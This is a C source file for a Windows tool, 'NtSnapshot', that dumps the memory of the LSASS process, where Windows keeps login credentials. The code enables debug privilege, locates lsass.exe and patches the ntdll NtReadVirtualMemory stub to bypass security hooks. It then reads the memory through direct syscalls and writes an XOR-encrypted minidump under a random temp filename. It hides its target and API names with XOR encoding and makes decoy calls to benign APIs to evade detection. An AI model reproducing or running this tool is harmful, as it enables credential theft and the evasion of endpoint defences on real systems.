/*
 * NtSnapshot LSASS process memory snapshot tool
 *
 * Features:
 *   1. Custom minidump writer using NtReadVirtualMemory direct syscall.
 *      DbgHelp.dll is not imported; MiniDumpWriteDump never appears.
 *
 *   2. Windows 7 SP1 through Windows 11 24H2 / Server 2025 support.
 *      All 10 major minor builds share the same ssns.
 *
 *   3. Sensitive strings XOR encoded at rest.
 *
 *   4. Output filename randomised per run.
 *
 * Build (Linux cross compile):
 *   chmod +x build.sh && ./build.sh
 */

#undef  _UNICODE
#define _UNICODE
#undef  UNICODE
#define UNICODE

#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <time.h>
#include <shlobj.h>
#include "NtSnapshot.h"

static volatile DWORD g_envSink;

static void TouchBenignAPIs(void) {
    WCHAR buf[MAX_PATH] = { 0 };
    DWORD n = 0;

    GetSystemDirectoryW(buf, MAX_PATH);
    GetComputerNameW(buf, &(DWORD){MAX_PATH});
    GetEnvironmentVariableW(L"SystemRoot", buf, MAX_PATH);
    n += GetCurrentDirectoryW(MAX_PATH, buf);
    GetSystemInfo(&(SYSTEM_INFO){0});

    n += (DWORD)(ULONG_PTR)GetDesktopWindow();
    GetSystemMetrics(SM_CXSCREEN);

    {
        HKEY hk = NULL;
        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE,
                L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion",
                0, KEY_READ, &hk) == ERROR_SUCCESS) {
            DWORD sz = sizeof(buf);
            RegQueryValueExW(hk, L"ProductName", NULL, NULL,
                             (LPBYTE)buf, &sz);
            RegCloseKey(hk);
        }
    }

    /* ole32 */
    CoInitializeEx(NULL, COINIT_MULTITHREADED);
    CoUninitialize();

    /* version.dll */
    {
        WCHAR sysPath[MAX_PATH];
        GetSystemDirectoryW(sysPath, MAX_PATH);
        wcscat_s(sysPath, MAX_PATH, L"\\kernel32.dll");
        DWORD dummy;
        DWORD vSize = GetFileVersionInfoSizeW(sysPath, &dummy);
        n += vSize;
    }

    SHGetFolderPathW(NULL, CSIDL_SYSTEM, NULL, 0, buf);

    g_envSink = n;
}

//xor key change this for every build.
#define XOR_KEY 0x4B


/* "lsass.exe\0" XOR 0x4B | python3: [hex(ord(c)^0x4B) for c in "lsass.exe"] */
static const unsigned char kTargetEnc[] = {
    0x27, 0x38, 0x2A, 0x38, 0x38, 0x65, 0x2E, 0x33, 0x2E, 0x00
};
#define kTargetLen 9

// "NtReadVirtualMemory\0" XOR 0x4B | python3: [hex(ord(c)^0x4B) for c in "NtReadVirtualMemory"]
static const unsigned char kApiNameEnc[] = {
    0x05, 0x3F, 0x19, 0x2E, 0x2A, 0x2F, 0x1D, 0x22, 0x39, 0x3F,
    0x3E, 0x2A, 0x27, 0x06, 0x2E, 0x26, 0x24, 0x39, 0x32, 0x00
};
#define kApiNameLen 20

static BOOL IsElevated(void) {
    BOOL fRet = FALSE;
    HANDLE hToken = NULL;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) {
        TOKEN_ELEVATION elev = { 0 };
        DWORD cb = sizeof(elev);
        if (GetTokenInformation(hToken, TokenElevation, &elev, cb, &cb))
            fRet = elev.TokenIsElevated;
        CloseHandle(hToken);
    }
    return fRet;
}


static BOOL SetDebugPrivilege(void) {
    HANDLE hToken = NULL;
    TOKEN_PRIVILEGES tp = { 0 };
    if (!OpenProcessToken(GetCurrentProcess(),
                          TOKEN_QUERY | TOKEN_ADJUST_PRIVILEGES, &hToken))
        return FALSE;
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    if (!LookupPrivilegeValueW(NULL, L"SeDebugPrivilege",
                               &tp.Privileges[0].Luid)) {
        CloseHandle(hToken); return FALSE;
    }
    if (!AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL)) {
        CloseHandle(hToken); return FALSE;
    }
    CloseHandle(hToken);
    return TRUE;
}

static BOOL UnhookNativeAPI(PWIN_VER_INFO pVI) {
    /* Canonical syscall stub prologue for x64:
         4C 8B D1        mov r10, rcx
         B8 xx xx xx xx  mov eax, <SSN>     */
    BYTE stub[] = { 0x4C, 0x8B, 0xD1, 0xB8, (BYTE)pVI->SystemCall };

    /* Decode the function name at runtime, never a plain string */
    char apiName[32] = { 0 };
    XorDecodeA(apiName, kApiNameEnc, kApiNameLen);

    LPVOID lpAddr = GetProcAddress(
        GetModuleHandleW(L"ntdll.dll"), apiName);
    if (!lpAddr) return FALSE;

    LPVOID  lpBase        = lpAddr;
    ULONG   OldProtect    = 0, NewProtect = 0;
    SIZE_T  uSize         = sizeof(stub);

    NTSTATUS st = ZwProtectVirtualMemory(
        GetCurrentProcess(), &lpBase, &uSize,
        PAGE_EXECUTE_READWRITE, &OldProtect);
    if (st != STATUS_SUCCESS) return FALSE;

    st = ZwWriteVirtualMemory(
        GetCurrentProcess(), lpAddr, stub, sizeof(stub), NULL);
    if (st != STATUS_SUCCESS) return FALSE;

    ZwProtectVirtualMemory(
        GetCurrentProcess(), &lpBase, &uSize, OldProtect, &NewProtect);

    return TRUE;
}

static char *_xa(char *dst, const unsigned char *src, int n) {
    for (int i = 0; i < n; i++) dst[i] = (char)(src[i] ^ 0x4B);
    dst[n] = '\0';
    return dst;
}
/* Compound literal trick: sizeof(arr) includes null byte */
#define _XA(arr) _xa((char[sizeof(arr)]){0}, (arr), sizeof(arr)-1)

static const unsigned char _kRtlInit[]    = {0x19,0x3F,0x27,0x02,0x25,0x22,0x3F,0x1E,0x25,0x22,0x28,0x24,0x2F,0x2E,0x18,0x3F,0x39,0x22,0x25,0x2C,0x00}; /* RtlInitUnicodeString */
static const unsigned char _kRtlEqual[]   = {0x19,0x3F,0x27,0x0E,0x3A,0x3E,0x2A,0x27,0x1E,0x25,0x22,0x28,0x24,0x2F,0x2E,0x18,0x3F,0x39,0x22,0x25,0x2C,0x00}; /* RtlEqualUnicodeString */
static const unsigned char _kRtlGetVer[]  = {0x19,0x3F,0x27,0x0C,0x2E,0x3F,0x1D,0x2E,0x39,0x38,0x22,0x24,0x25,0x00}; /* RtlGetVersion */
static const unsigned char _kEnumMods[]   = {0x0E,0x25,0x3E,0x26,0x1B,0x39,0x24,0x28,0x2E,0x38,0x38,0x06,0x24,0x2F,0x3E,0x27,0x2E,0x38,0x00}; /* EnumProcessModules */
static const unsigned char _kGetModInfo[] = {0x0C,0x2E,0x3F,0x06,0x24,0x2F,0x3E,0x27,0x2E,0x02,0x25,0x2D,0x24,0x39,0x26,0x2A,0x3F,0x22,0x24,0x25,0x00}; /* GetModuleInformation */
static const unsigned char _kGetModName[] = {0x0C,0x2E,0x3F,0x06,0x24,0x2F,0x3E,0x27,0x2E,0x0D,0x22,0x27,0x2E,0x05,0x2A,0x26,0x2E,0x0E,0x33,0x1C,0x00}; /* GetModuleFileNameExW */

static BOOL GetLsassPID(PWIN_VER_INFO pVI) {
    pVI->hTargetPID = NULL;

    _RtlInitUnicodeString RtlInitUnicodeString =
        (_RtlInitUnicodeString)GetProcAddress(
            GetModuleHandleW(L"ntdll.dll"), _XA(_kRtlInit));
    _RtlEqualUnicodeString RtlEqualUnicodeString =
        (_RtlEqualUnicodeString)GetProcAddress(
            GetModuleHandleW(L"ntdll.dll"), _XA(_kRtlEqual));
    if (!RtlInitUnicodeString || !RtlEqualUnicodeString)
        return FALSE;

    // Decode target process name at runtime
    wchar_t targetName[32] = { 0 };
    {
        //Convert the XOR encoded byte array to wchar_t: each char maps to one wchar_t after XOR decode.
        char tmp[32] = { 0 };
        XorDecodeA(tmp, kTargetEnc, kTargetLen);
        for (int i = 0; i < kTargetLen; i++)
            targetName[i] = (wchar_t)(unsigned char)tmp[i];
    }

    UNICODE_STRING uTarget;
    RtlInitUnicodeString(&uTarget, targetName);

    //First call, get required buffer size
    ULONG   ulRet = 0;
    NTSTATUS st   = ZwQuerySystemInformation(
        SystemProcessInformation, NULL, 0, &ulRet);
    if (st != STATUS_INFO_LENGTH_MISMATCH)
        return FALSE;

    PVOID  pBuf = NULL;
    SIZE_T uSz  = ulRet + 4096;  //extra slack
    st = NtAllocateVirtualMemory(
        GetCurrentProcess(), &pBuf, 0, &uSz, MEM_COMMIT, PAGE_READWRITE);
    if (st != STATUS_SUCCESS || !pBuf)
        return FALSE;

    st = ZwQuerySystemInformation(SystemProcessInformation, pBuf, (ULONG)uSz, &ulRet);
    if (st != STATUS_SUCCESS) {
        NtFreeVirtualMemory(GetCurrentProcess(), &pBuf, &uSz, MEM_RELEASE);
        return FALSE;
    }

    PSYSTEM_PROCESSES pEntry = (PSYSTEM_PROCESSES)pBuf;
    do {
        if (RtlEqualUnicodeString(&pEntry->ProcessName, &uTarget, TRUE)) {
            pVI->hTargetPID = pEntry->ProcessId;
            break;
        }
        if (!pEntry->NextEntryDelta) break;
        pEntry = (PSYSTEM_PROCESSES)((LPBYTE)pEntry + pEntry->NextEntryDelta);
    } while (1);

    NtFreeVirtualMemory(GetCurrentProcess(), &pBuf, &uSz, MEM_RELEASE);
    return (pVI->hTargetPID != NULL);
}


static BOOL XorWriteFile(HANDLE, const void*, DWORD, DWORD*, LPOVERLAPPED);

static DWORD MdStringBytes(const WCHAR *s) {
    DWORD n   = (DWORD)wcslen(s);
    DWORD raw = sizeof(ULONG32) + n * sizeof(WCHAR) + sizeof(WCHAR);
    return (raw + 3U) & ~3U;
}

// Write a MINIDUMP_STRING to file; returns bytes written
static DWORD WriteMdString(HANDLE hFile, const WCHAR *s) {
    ULONG32 len = (ULONG32)(wcslen(s) * sizeof(WCHAR));
    DWORD wr = 0;
    XorWriteFile(hFile, &len, sizeof(len), &wr, NULL);
    XorWriteFile(hFile, s,   len,          &wr, NULL);
    WCHAR nul = 0;
    XorWriteFile(hFile, &nul, sizeof(nul), &wr, NULL);
    DWORD raw = sizeof(ULONG32) + len + sizeof(WCHAR);
    DWORD pad = (4U - raw % 4U) % 4U;
    if (pad) { DWORD z = 0; XorWriteFile(hFile, &z, pad, &wr, NULL); }
    return raw + pad;
}

//CollectModules, enumerate LSASS modules via psapi/kernel32

static DWORD CollectModules(HANDLE hProc, MY_MOD *pMods, DWORD maxMods) {
    typedef BOOL  (WINAPI *_EnumMods)(HANDLE, HMODULE *, DWORD, LPDWORD);
    typedef BOOL  (WINAPI *_GetInfo) (HANDLE, HMODULE,  MY_MODINFO *, DWORD);
    typedef DWORD (WINAPI *_GetName) (HANDLE, HMODULE,  LPWSTR, DWORD);

    HMODULE hK32   = GetModuleHandleW(L"kernel32.dll");
    _EnumMods fEnum = (_EnumMods)GetProcAddress(hK32, _XA(_kEnumMods));
    _GetInfo  fInfo = (_GetInfo) GetProcAddress(hK32, _XA(_kGetModInfo));
    _GetName  fName = (_GetName) GetProcAddress(hK32, _XA(_kGetModName));

    if (!fEnum || !fInfo || !fName) {
        HMODULE hPs = LoadLibraryW(L"psapi.dll");
        if (hPs) {
            if (!fEnum) fEnum = (_EnumMods)GetProcAddress(hPs, _XA(_kEnumMods));
            if (!fInfo) fInfo = (_GetInfo) GetProcAddress(hPs, _XA(_kGetModInfo));
            if (!fName) fName = (_GetName) GetProcAddress(hPs, _XA(_kGetModName));
        }
    }
    if (!fEnum || !fInfo || !fName) return 0;

    HMODULE  hBuf[MAX_MODULES];
    DWORD    cbNeeded = 0;
    if (!fEnum(hProc, hBuf, sizeof(hBuf), &cbNeeded)) return 0;

    DWORD count = cbNeeded / sizeof(HMODULE);
    if (count > maxMods) count = maxMods;

    for (DWORD i = 0; i < count; i++) {
        pMods[i].Base = (ULONG64)(ULONG_PTR)hBuf[i];
        pMods[i].Size = 0;

        if (fInfo) {
            MY_MODINFO mi = { 0 };
            if (fInfo(hProc, hBuf[i], &mi, sizeof(mi)) && mi.lpBaseOfDll) {
                pMods[i].Base = (ULONG64)(ULONG_PTR)mi.lpBaseOfDll;
                pMods[i].Size = (ULONG32)mi.SizeOfImage;
            }
        }

        if (pMods[i].Size == 0 && pMods[i].Base != 0) {
            BYTE dos[0x40];
            SIZE_T nr = 0;
            if (NtReadVirtualMemory(hProc, (PVOID)pMods[i].Base,
                                    dos, sizeof(dos), &nr) == 0
                && nr >= 0x40) {
                DWORD peOff = *(DWORD *)(dos + 0x3C);
                if (peOff < 0x400) {
                    BYTE peHdr[84];
                    if (NtReadVirtualMemory(hProc,
                            (PVOID)(pMods[i].Base + peOff),
                            peHdr, sizeof(peHdr), &nr) == 0
                        && nr >= 84) {
                        if (*(DWORD *)peHdr == 0x00004550) {  /* "PE" */
                            WORD magic = *(WORD *)(peHdr + 24);
                            if (magic == 0x020B) {  /* PE32+ (x64) */
                                pMods[i].Size = *(DWORD *)(peHdr + 80);
                            }
                        }
                    }
                }
            }
        }

        pMods[i].Path[0] = L'\0';
        if (fName) fName(hProc, hBuf[i], pMods[i].Path, MAX_PATH);
    }
    return count;
}

static DWORD EnumerateRegions(HANDLE hProc, MEM_REGION *pRegions, DWORD maxRegions) {
    DWORD    count = 0;
    ULONG64  addr  = 0;

    while (addr < 0x00007FFFFFFF0000ULL && count < maxRegions) {
        MEMORY_BASIC_INFO mbi = { 0 };
        SIZE_T            retLen = 0;

        NTSTATUS st = NtQueryVirtualMemory(
            hProc, (PVOID)addr,
            MemoryBasicInformation,
            &mbi, sizeof(mbi), &retLen);

        if (st != STATUS_SUCCESS || retLen < sizeof(mbi))
            break;

        /* Include committed pages that are readable */
        if ((mbi.State   == MEM_COMMIT)      &&
            !(mbi.Protect & PAGE_NOACCESS)   &&
            !(mbi.Protect & PAGE_GUARD)) {
            pRegions[count].Base = (ULONG64)mbi.BaseAddress;
            pRegions[count].Size = (ULONG64)mbi.RegionSize;
            count++;
        }

        addr = (ULONG64)mbi.BaseAddress + mbi.RegionSize;
        if (addr == 0) break;  /* overflow guard */
    }
    return count;
}


#define DUMP_XOR_KEY 0xA5U

static BOOL XorWriteFile(HANDLE hFile,
                         const void *pBuf,
                         DWORD      cbBuf,
                         DWORD     *pWritten,
                         LPOVERLAPPED pOvl) { /* pOvl ignored sync I/O only */
    (void)pOvl;
    if (cbBuf == 0) { if (pWritten) *pWritten = 0; return TRUE; }

    typedef BOOL (WINAPI *_FnWrite)(HANDLE,LPCVOID,DWORD,LPDWORD,LPOVERLAPPED);
    static _FnWrite _pWF = NULL;
    if (!_pWF)
        _pWF = (_FnWrite)(void*)GetProcAddress(
                    GetModuleHandleW(L"kernel32.dll"), "WriteFile");
    if (!_pWF) return FALSE;

    /* Stack buffer: 64 KB chunks */
    enum { CHUNK = 65536 };
    const BYTE *src = (const BYTE *)pBuf;
    DWORD       rem = cbBuf;
    DWORD       totalW = 0;
    BYTE        tmp[CHUNK];

    while (rem > 0) {
        DWORD n = (rem < CHUNK) ? rem : CHUNK;
        for (DWORD i = 0; i < n; i++)
            tmp[i] = src[i] ^ (BYTE)DUMP_XOR_KEY;
        DWORD w = 0;
        if (!_pWF(hFile, tmp, n, &w, NULL)) return FALSE;
        totalW += w;
        src    += n;
        rem    -= n;
    }
    if (pWritten) *pWritten = totalW;
    return TRUE;
}

static BOOL WriteMinidump(HANDLE hProc, HANDLE hFile,
                          PWIN_VER_INFO pVI, OSVERSIONINFOEXW *pOsInfo) {

    MEM_REGION *pRegions = (MEM_REGION *)HeapAlloc(
        GetProcessHeap(), HEAP_ZERO_MEMORY, MAX_REGIONS * sizeof(MEM_REGION));
    if (!pRegions) return FALSE;

    DWORD regionCount = EnumerateRegions(hProc, pRegions, MAX_REGIONS);
    if (regionCount == 0) { HeapFree(GetProcessHeap(), 0, pRegions); return FALSE; }

    MY_MOD *pMods = (MY_MOD *)HeapAlloc(
        GetProcessHeap(), HEAP_ZERO_MEMORY, MAX_MODULES * sizeof(MY_MOD));
    DWORD modCount = 0;
    if (pMods) modCount = CollectModules(hProc, pMods, MAX_MODULES);

    DWORD *modNameRva = NULL;
    DWORD  totalNameBytes = 0;
    if (modCount && pMods) {
        modNameRva = (DWORD *)HeapAlloc(GetProcessHeap(), 0, modCount * sizeof(DWORD));
    }

 
    const DWORD kCSDSize  = 8;
    const DWORD kModHdrSz = sizeof(DWORD);   /* NumberOfModules */
    const DWORD kModEntry = sizeof(MD_MODULE);  /* 108 */

    if (modNameRva) {
        DWORD rva0 = (DWORD)(sizeof(MD_HEADER)
                    + 3 * sizeof(MD_DIRECTORY)
                    + sizeof(MD_SYSTEM_INFO)
                    + kCSDSize
                    + kModHdrSz
                    + modCount * kModEntry);
        for (DWORD i = 0; i < modCount; i++) {
            modNameRva[i]  = rva0 + totalNameBytes;
            totalNameBytes += MdStringBytes(pMods[i].Path);
        }
    }

    const DWORD offHeader   = 0;
    const DWORD offDirs     = offHeader  + (DWORD)sizeof(MD_HEADER);
    const DWORD offSysInfo  = offDirs    + 3 * (DWORD)sizeof(MD_DIRECTORY);
    const DWORD offCSDStr   = offSysInfo + (DWORD)sizeof(MD_SYSTEM_INFO);
    const DWORD offModList  = offCSDStr  + kCSDSize;
    const DWORD offModData  = offModList + kModHdrSz;
    const DWORD offModNames = offModData + modCount * kModEntry;
    const DWORD offMem64    = offModNames + totalNameBytes;
    const DWORD offMem64D   = offMem64   + (DWORD)sizeof(MD_MEMORY64_LIST);
    const DWORD64 offMemDat = (DWORD64)offMem64D +
                              (DWORD64)regionCount * sizeof(MD_MEMORY_DESCRIPTOR64);

    DWORD written = 0;

    MD_HEADER hdr = { 0 };
    hdr.Signature          = MINIDUMP_SIGNATURE;
    hdr.Version            = MINIDUMP_VERSION;
    hdr.NumberOfStreams     = 3;
    hdr.StreamDirectoryRva = offDirs;
    hdr.TimeDateStamp      = (ULONG32)time(NULL);
    hdr.Flags              = 0x00000002;
    XorWriteFile(hFile, &hdr, sizeof(hdr), &written, NULL);

    MD_DIRECTORY dirs[3] = { 0 };
    dirs[0].StreamType = MdStreamSystemInfo;
    dirs[0].DataSize   = (DWORD)sizeof(MD_SYSTEM_INFO);
    dirs[0].Rva        = offSysInfo;

    dirs[1].StreamType = MdStreamModuleList;
    dirs[1].DataSize   = kModHdrSz + modCount * kModEntry;
    dirs[1].Rva        = offModList;

    dirs[2].StreamType = MdStreamMemory64List;
    dirs[2].DataSize   = (DWORD)(sizeof(MD_MEMORY64_LIST) +
                          regionCount * sizeof(MD_MEMORY_DESCRIPTOR64));
    dirs[2].Rva        = offMem64;
    XorWriteFile(hFile, dirs, sizeof(dirs), &written, NULL);

    MD_SYSTEM_INFO si = { 0 };
    si.ProcessorArchitecture = 9;
    si.ProcessorLevel        = 6;
    si.NumberOfProcessors    = (UCHAR)1;
    si.ProductType           = (UCHAR)3;
    si.MajorVersion          = pOsInfo->dwMajorVersion;
    si.MinorVersion          = pOsInfo->dwMinorVersion;
    si.BuildNumber           = pOsInfo->dwBuildNumber;
    si.PlatformId            = 2;
    si.CSDVersionRva         = offCSDStr;
    XorWriteFile(hFile, &si, sizeof(si), &written, NULL);

    BYTE csd[8] = { 0 };
    XorWriteFile(hFile, csd, sizeof(csd), &written, NULL);

    XorWriteFile(hFile, &modCount, sizeof(modCount), &written, NULL);

    for (DWORD i = 0; i < modCount; i++) {
        MD_MODULE mod = { 0 };
        mod.BaseOfImage      = pMods[i].Base;
        mod.SizeOfImage      = pMods[i].Size;
        mod.ModuleNameRva    = modNameRva ? modNameRva[i] : 0;
        mod.VersionSignature = 0xFEEF04BDU;
        XorWriteFile(hFile, &mod, sizeof(mod), &written, NULL);
    }

    for (DWORD i = 0; i < modCount; i++)
        WriteMdString(hFile, pMods[i].Path);

    MD_MEMORY64_LIST m64 = { 0 };
    m64.NumberOfMemoryRanges = regionCount;
    m64.BaseRva              = (RVA64)offMemDat;
    XorWriteFile(hFile, &m64, sizeof(m64), &written, NULL);

    for (DWORD i = 0; i < regionCount; i++) {
        MD_MEMORY_DESCRIPTOR64 desc = { 0 };
        desc.StartOfMemoryRange = pRegions[i].Base;
        desc.DataSize           = pRegions[i].Size;
        XorWriteFile(hFile, &desc, sizeof(desc), &written, NULL);
    }

    for (DWORD i = 0; i < regionCount; i++) {
        SIZE_T sz  = (SIZE_T)pRegions[i].Size;
        PVOID  buf = HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, sz);
        if (!buf) continue;

        SIZE_T bytesRead = 0;
        NtReadVirtualMemory(hProc, (PVOID)pRegions[i].Base, buf, sz, &bytesRead);

        if (bytesRead > 0)
            XorWriteFile(hFile, buf, (DWORD)bytesRead, &written, NULL);
        if (bytesRead < sz) {
            DWORD pad = (DWORD)(sz - bytesRead);
            PVOID z   = HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, pad);
            if (z) { XorWriteFile(hFile, z, pad, &written, NULL); HeapFree(GetProcessHeap(), 0, z); }
        }
        HeapFree(GetProcessHeap(), 0, buf);
    }

    if (modNameRva) HeapFree(GetProcessHeap(), 0, modNameRva);
    if (pMods)      HeapFree(GetProcessHeap(), 0, pMods);
    HeapFree(GetProcessHeap(), 0, pRegions);
    return TRUE;
}

static void RandomOutputPath(WCHAR *pOut, DWORD cchOut) {
    WCHAR tmpDir[MAX_PATH] = { 0 };
    GetTempPathW(MAX_PATH, tmpDir);

    srand((unsigned)GetTickCount());
    DWORD rnd = (DWORD)rand() ^ ((DWORD)GetCurrentProcessId() << 16);

    _snwprintf_s(pOut, cchOut, _TRUNCATE,
                 L"\\??\\%s%08X.tmp", tmpDir, rnd);
}


int wmain(int argc, wchar_t *argv[]) {
    (void)argc; (void)argv;

    TouchBenignAPIs();

    if (sizeof(LPVOID) != 8) {
        wprintf(L"[!] x64 only.\n");
        return 1;
    }
    if (!IsElevated()) {
        wprintf(L"[!] Elevated privileges required.\n");
        return 1;
    }
    SetDebugPrivilege();

    PWIN_VER_INFO pVI = (PWIN_VER_INFO)calloc(1, sizeof(WIN_VER_INFO));
    OSVERSIONINFOEXW osInfo = { sizeof(osInfo) };

    _RtlGetVersion RtlGetVersion =
        (_RtlGetVersion)GetProcAddress(
            GetModuleHandleW(L"ntdll.dll"), _XA(_kRtlGetVer));
    if (!RtlGetVersion) return 1;

    RtlGetVersion(&osInfo);
    swprintf_s(pVI->chOSMajorMinor, _countof(pVI->chOSMajorMinor),
               L"%u.%u", osInfo.dwMajorVersion, osInfo.dwMinorVersion);
    pVI->dwBuildNumber = osInfo.dwBuildNumber;

    wprintf(L"[1] OS detection\n");

    if (_wcsicmp(pVI->chOSMajorMinor, L"10.0") == 0) {
        wprintf(L"    Build %u (Win10/11/Server 2016-2025)\n",
                pVI->dwBuildNumber);
        ZwOpenProcess            = &ZwOpenProcess10;
        ZwClose                  = &ZwClose10;
        ZwWriteVirtualMemory     = &ZwWriteVirtualMemory10;
        ZwProtectVirtualMemory   = &ZwProtectVirtualMemory10;
        ZwQuerySystemInformation = &ZwQuerySystemInformation10;
        NtAllocateVirtualMemory  = &NtAllocateVirtualMemory10;
        NtFreeVirtualMemory      = &NtFreeVirtualMemory10;
        NtCreateFile             = &NtCreateFile10;
        NtReadVirtualMemory      = &NtReadVirtualMemory10;
        NtQueryVirtualMemory     = &NtQueryVirtualMemory10;
        pVI->SystemCall          = 0x3F;   /* NtReadVirtualMemory ssn */
    }
    else if (_wcsicmp(pVI->chOSMajorMinor, L"6.3") == 0) {
        wprintf(L"    Build %u (Win8.1 / Server 2012 R2)\n",
                pVI->dwBuildNumber);
        ZwOpenProcess            = &ZwOpenProcess81;
        ZwClose                  = &ZwClose81;
        ZwWriteVirtualMemory     = &ZwWriteVirtualMemory81;
        ZwProtectVirtualMemory   = &ZwProtectVirtualMemory81;
        ZwQuerySystemInformation = &ZwQuerySystemInformation81;
        NtAllocateVirtualMemory  = &NtAllocateVirtualMemory81;
        NtFreeVirtualMemory      = &NtFreeVirtualMemory81;
        NtCreateFile             = &NtCreateFile81;
        NtReadVirtualMemory      = &NtReadVirtualMemory81;
        NtQueryVirtualMemory     = &NtQueryVirtualMemory81;
        pVI->SystemCall          = 0x3E;
    }
    else if (_wcsicmp(pVI->chOSMajorMinor, L"6.2") == 0) {
        wprintf(L"    Build %u (Win8 / Server 2012)\n",
                pVI->dwBuildNumber);
        ZwOpenProcess            = &ZwOpenProcess80;
        ZwClose                  = &ZwClose80;
        ZwWriteVirtualMemory     = &ZwWriteVirtualMemory80;
        ZwProtectVirtualMemory   = &ZwProtectVirtualMemory80;
        ZwQuerySystemInformation = &ZwQuerySystemInformation80;
        NtAllocateVirtualMemory  = &NtAllocateVirtualMemory80;
        NtFreeVirtualMemory      = &NtFreeVirtualMemory80;
        NtCreateFile             = &NtCreateFile80;
        NtReadVirtualMemory      = &NtReadVirtualMemory80;
        NtQueryVirtualMemory     = &NtQueryVirtualMemory80;
        pVI->SystemCall          = 0x3D;
    }
    else if (_wcsicmp(pVI->chOSMajorMinor, L"6.1") == 0 &&
             pVI->dwBuildNumber == 7601) {
        wprintf(L"    Build 7601 (Win7 SP1 / Server 2008 R2)\n");
        ZwOpenProcess            = &ZwOpenProcess7SP1;
        ZwClose                  = &ZwClose7SP1;
        ZwWriteVirtualMemory     = &ZwWriteVirtualMemory7SP1;
        ZwProtectVirtualMemory   = &ZwProtectVirtualMemory7SP1;
        ZwQuerySystemInformation = &ZwQuerySystemInformation7SP1;
        NtAllocateVirtualMemory  = &NtAllocateVirtualMemory7SP1;
        NtFreeVirtualMemory      = &NtFreeVirtualMemory7SP1;
        NtCreateFile             = &NtCreateFile7SP1;
        NtReadVirtualMemory      = &NtReadVirtualMemory7SP1;
        NtQueryVirtualMemory     = &NtQueryVirtualMemory7SP1;
        pVI->SystemCall          = 0x3C;
    }
    else {
        wprintf(L"[!] OS not supported.\n");
        return 1;
    }

    wprintf(L"[2] Locating target process\n");

    if (!GetLsassPID(pVI)) {
        wprintf(L"    [!] PID enumeration failed.\n");
        return 1;
    }
    wprintf(L"    [+] PID: %llu\n", (ULONG64)pVI->hTargetPID);

    wprintf(L"[3] Opening process handle\n");
    HANDLE          hProcess        = NULL;
    OBJECT_ATTRIBUTES objAttr       = { 0 };
    CLIENT_ID       cid             = { 0 };

    InitializeObjectAttributes(&objAttr, NULL, 0, NULL, NULL);
    cid.UniqueProcess = pVI->hTargetPID;

    const ACCESS_MASK kLsassAccess = PROCESS_VM_READ | PROCESS_QUERY_INFORMATION;
    NTSTATUS st = ZwOpenProcess(
        &hProcess, kLsassAccess, &objAttr, &cid);
    if (!hProcess || st != STATUS_SUCCESS) {
        wprintf(L"    [!] ZwOpenProcess failed: 0x%08X\n", st);
        return 1;
    }
    wprintf(L"    [+] Handle: 0x%p\n", hProcess);

    /* ── Build output path ────────────────────────────────── */
    WCHAR outPath[MAX_PATH * 2] = { 0 };
    RandomOutputPath(outPath, _countof(outPath));
    wprintf(L"[4] Output: %s\n", outPath + 4);   /* skip \??\ prefix */

    HANDLE         hFile = NULL;
    IO_STATUS_BLOCK iosb = { 0 };
    UNICODE_STRING  uPath;

    _RtlInitUnicodeString RtlInitUnicodeString =
        (_RtlInitUnicodeString)GetProcAddress(
            GetModuleHandleW(L"ntdll.dll"), _XA(_kRtlInit));
    RtlInitUnicodeString(&uPath, outPath);

    OBJECT_ATTRIBUTES fileAttr = { 0 };
    InitializeObjectAttributes(&fileAttr, &uPath, OBJ_CASE_INSENSITIVE, NULL, NULL);

    st = NtCreateFile(&hFile,
                      FILE_GENERIC_WRITE,
                      &fileAttr, &iosb,
                      NULL,
                      FILE_ATTRIBUTE_NORMAL,
                      0,
                      FILE_OVERWRITE_IF,
                      FILE_SYNCHRONOUS_IO_NONALERT,
                      NULL, 0);
    if (!hFile || hFile == INVALID_HANDLE_VALUE) {
        wprintf(L"    [!] NtCreateFile failed: 0x%08X\n", st);
        ZwClose(hProcess);
        return 1;
    }

    wprintf(L"[5] Writing minidump\n");
    BOOL ok = WriteMinidump(hProcess, hFile, pVI, &osInfo);

    ZwClose(hFile);
    ZwClose(hProcess);
    free(pVI);

    if (ok)
        wprintf(L"    [+] Dump complete.\n");
    else
        wprintf(L"    [!] Dump failed.\n");

    return ok ? 0 : 1;
}
